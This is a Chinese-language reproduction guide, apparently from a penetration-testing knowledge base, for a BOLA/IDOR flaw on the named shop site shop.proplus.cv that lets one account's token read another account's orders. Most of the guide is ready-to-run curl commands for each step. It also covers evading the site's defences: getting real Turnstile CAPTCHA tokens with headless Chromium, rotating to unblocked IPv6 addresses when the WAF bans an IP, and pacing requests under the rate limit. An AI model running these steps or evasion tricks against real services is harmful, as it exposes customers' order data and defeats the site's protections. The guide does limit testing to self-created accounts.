# shop.proplus.cv 会员订单面跨账号归属绑定失效（/api/account/orders）

## 一句话结论
持有**任意一个自建账号**的 Bearer，就能读到**另一个自建账号（不同邮箱）**的订单列表与订单详情。token 验签是真实在位的（改签名末位立即 401），缺陷在「订单视图 → 账号主体」的**归属绑定维度**，属于 BOLA/IDOR 类。

## 指纹 / 适用面
- 产品：ProPlus 系兑换/直充站（Node 后端进程 proplus-bff，Cloudflare + 宝塔 WAF 前置）
- 注册面：`POST /api/account/register` → `{"ok":true,"id":<uid>,"email":"...","token":"..."}`
- 建单面：`POST /api/orders/create-and-pay` → 回 `order_no / amount_cents / pay_url / account_token / account_email`
- 读单面：`GET /api/account/orders`、`GET /api/account/orders/{order_no}`
- Bearer 形态：`<uid>.<毫秒时间戳>.<64位hex HMAC>`，约 84 字符

## 前置条件
1. **两个自建账号，两条不同链路、两个不同邮箱**（这是判定的根基）：
   - A：`POST /api/account/register` 自设密码，拿 `id` + `token`
   - B：`POST /api/orders/create-and-pay` guest 建单自动派生的 `account_token`
2. A 的 Bearer 一个
3. 真 Turnstile token **只在注册 / 建单时需要**（本例 cf_token 长达 794 字符）；读单接口不需要 Turnstile、不需要 Cookie
4. 通道：干净出口 + `curl --noproxy '*'` + 串行 ≥3.3s。IPv4 被应用层封（403 `ip_blocked` / 1126B「网站防火墙」）时换未封的 IPv6 /128（`curl -6 --interface <addr>`，见 kb#27496）

## 复现步骤（4 发 + 1 发阴性对照）

### 0) 先打空基线（必做，否则后面没有对照）
```bash
H='https://shop.proplus.cv'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36'
TK_A='<A的84字符Bearer>'
curl -sk --noproxy '*' -H "Authorization: Bearer $TK_A" -H "User-Agent: $UA" "$H/api/account/orders"
```
判据：A 尚无订单时应为
`{"ok":true,"email":"<A邮箱>","orders":[],"unpaid_minutes":<n>}`
记下 `email` 是 A 自己的、`orders` 为空——这就是后续阳性判据的参照系。

### 1) 建 A（已有可跳过）
```bash
curl -sk --noproxy '*' -X POST "$H/api/account/register" -H 'Content-Type: application/json' -d '{
  "email":"<A邮箱>","password":"<强口令>","cf_token":"<真Turnstile token>"}'
# 200 {"ok":true,"id":<uid>,"email":"<A邮箱>","token":"<uid>.<ts>.<hmac>"}
```

### 2) 建 B（guest 建单，自动派生第二枚 token）
```bash
curl -sk --noproxy '*' -X POST "$H/api/orders/create-and-pay" -H 'Content-Type: application/json' -d '{
  "slug":"gpt-codex-250","sku_id":21,"quantity":1,"pay_type":"alipay","mode":"api",
  "device":"pc","fp":"<独立设备指纹，别复用A的>","email":"<B邮箱>","order_password":"<自设>",
  "cf_token":"<真Turnstile token>"}'
# 200 {"ok":true,"order_no":"<ORDER_B>","amount_cents":7900,"pay_url":"...",
#      "account_token":"<B的token>","account_email":"<B邮箱>"}
```
**关键观察点（能提前预判缺陷形态）**：本例 B 的 `account_token` 首段（uid 段）与 A 的 `id` 相同（都是 `357`）。
复验时先做这一步：
```bash
echo "$TK_A"     | cut -d. -f1
echo "$TK_B"     | cut -d. -f1   # 若相同 → guest 建单签发的是同一账号主体 id 的 token
```

### 3) 主判据（一发定生死）：用 A 的 token 读列表
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TK_A" -H "User-Agent: $UA" "$H/api/account/orders"
```
阳性判据（本次实测值）：
- HTTP **200 / 约 337B**
- 返回体 `email` 字段 = **B 的邮箱**（不是 A 的）
- `orders[]` 中出现 `order_no = <ORDER_B>`
- 订单对象明细完整：`status=pending`、`amount_cents=7900`、`quantity=1`、`product_title`（如「Codex 250 额度」）、`sku_name`（如「250点」）、`created_at`、`paid_at/delivered_at/card`

### 4) 定向读数：用 A 的 token 取 B 的单号
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TK_A" -H "User-Agent: $UA" \
  "$H/api/account/orders/<ORDER_B>"
```
- 正确实现应为 401 / 403 / 404
- 本次实测：**200 / 约 310B**，完整回吐 `order_no`、`status`、交付类型字段（值为 `ondemand`）、`amount_cents`、`quantity`、`product_title`、`sku_name`、`created_at`、`paid_at`、`delivered_at`、`invoice_type`、`invoice_status` 与 `card`

### 5) 阴性对照（必做，否则容易把「账号体系本来共用」误判成漏洞）
把 A token 的**签名末位**改掉，`uid` 段与时间戳段保持不动：
```bash
TK_TAMPER="${TK_A%?}0"    # 末位 hex 替换（确保与原值不同）
curl -sk --noproxy '*' -H "Authorization: Bearer $TK_TAMPER" -H "User-Agent: $UA" "$H/api/account/orders"
```
- 期望并实测：**401 / 34B `{"ok":false,"code":"unauthorized"}`**
- 意义：证明验签路径真实生效；因此第 3/4 步的跨账号返回不是「token 不校验」，而是**验签通过后按错误维度取订单**

## 判据速查表
| 观察 | 结论 |
|---|---|
| A token → `email` 与 `orders` 全是 A 自己 | 未命中（归属隔离正常） |
| A token → `email` 为 B、`orders` 含 B 的单 | **命中：跨账号归属绑定失效** |
| A token → 200 但 `orders:[]` | 空结果假阴性：先用 B 建一笔单再复测 |
| A token 篡改签名末位 → 401 | 阴性对照成立，验签在位 |
| 随机/缺失 token → 401/403 | 只是门禁基线，**不构成**归属缺陷证据 |

## 常见失败原因（按踩坑频率排序）
1. **Turnstile 没换到真 token**：注册与建单都要真 token（数百字符）。裸 curl 造 token 必失败；用 xvfb 有头 Chromium 在页面上下文取 token，并在页面上下文里发 fetch 建单，再用 curl 带同一 token 逐发复验。
2. **IPv4 出口被应用层封**：`403 ip_blocked` 或 1126B「网站防火墙」通常是 proplus-bff/宝塔按 IP 记账，不是 Cloudflare 拦；换未封的 IPv6 /128，`curl -6 --interface <addr> --noproxy '*'`。
3. **走了代理**：平台/本机 mitm 代理会改写响应体或 TLS EOF → 全阴性假结论。一律 `--noproxy '*'`（python 用 `requests(trust_env=False)` 或 `urllib ProxyHandler({})`）。
4. **只测一个账号**：用同一账号 token 查自己的单永远「正常」。必须两个独立邮箱、两条独立建号链路交叉，并先取 A 的空基线。
5. **token 拼错**：`Authorization: Bearer <uid>.<ts>.<hmac>`，84 字符三段缺一不可；截断/少段会直接 401，容易被误读成「归属校验有效」。
6. **复用设备指纹**：B 建单若复用 A 的 `fp`，可能落到同一设备维度，掩盖或改变现象。B 用独立 `fp`。
7. **等待时间不足**：串行 ≥3.3s；过快易触发平台限频，返回体被截断会被误判为鉴权失败。

## 边界与合规
- 只用任务内自建的账号与自建订单；**不要**做 uid 邻号枚举、不要读任何第三方数据。
- 本例只验证「读」；写面（改单/取消/发货）未测，不要顺手扩面。

## 延伸确认（未验证，仅作复验提示）
若第三个全新邮箱走 guest `create-and-pay` 后，其 `account_token` 首段仍是同一个 uid，则说明未登录建单会**一律挂到某个既有 account_id 主体**上——这会把影响面从「两个自建账号互读」扩大到「匿名游客订单落到既有账号视图」。需用第三个独立邮箱复验该前缀后再下结论，未复验前不要写进报告。